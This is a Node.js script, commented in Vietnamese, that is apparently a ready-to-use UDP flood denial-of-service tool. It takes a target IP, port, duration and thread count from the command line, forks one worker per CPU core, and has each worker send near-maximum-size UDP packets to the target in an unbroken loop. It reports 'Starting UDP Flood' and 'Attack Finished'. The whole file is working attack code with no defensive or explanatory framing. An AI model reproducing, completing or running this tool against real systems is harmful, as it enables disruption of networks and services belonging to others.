const dgram = require('dgram');
const cluster = require('cluster');
const fs = require('fs');
const os = require('os');

// Cấu hình
const PAYLOAD_FILE = "payload.txt"; // File 5MB bạn đã tạo
const target_ip = process.argv[2];
const target_port = parseInt(process.argv[3]);
const duration = parseInt(process.argv[4]);
const threads = parseInt(process.argv[5]) || os.cpus().length;

if (process.argv.length < 6) {
    console.log("Usage: node udp.js [IP] [PORT] [TIME] [THREADS]");
    process.exit();
}

if (cluster.isMaster) {
    console.log(`🔥 Starting UDP Flood on ${target_ip}:${target_port}`);
    console.log(`🚀 Threads: ${threads} | Time: ${duration}s`);

    // Tạo các tiến trình con để tận dụng đa nhân CPU
    for (let i = 0; i < threads; i++) {
        cluster.fork();
    }

    setTimeout(() => {
        console.log("✅ Attack Finished.");
        process.exit();
    }, duration * 1000);

} else {
    // Luồng xử lý của tiến trình con
    const client = dgram.createSocket('udp4');
    
    // Đọc payload 5MB vào RAM một lần duy nhất
    let data;
    try {
        data = fs.readFileSync(PAYLOAD_FILE);
    } catch (e) {
        // Nếu không có file, tự tạo một buffer ngẫu nhiên 64KB (tối đa của UDP)
        data = Buffer.alloc(65507, 'X');
    }

    const attack = () => {
        // Gửi liên tục không nghỉ
        client.send(data, 0, data.length, target_port, target_ip, (err) => {
            // Dùng setImmediate để tạo vòng lặp không gây treo CPU (nhanh hơn setInterval)
            setImmediate(attack);
        });
    };

    attack();
          }

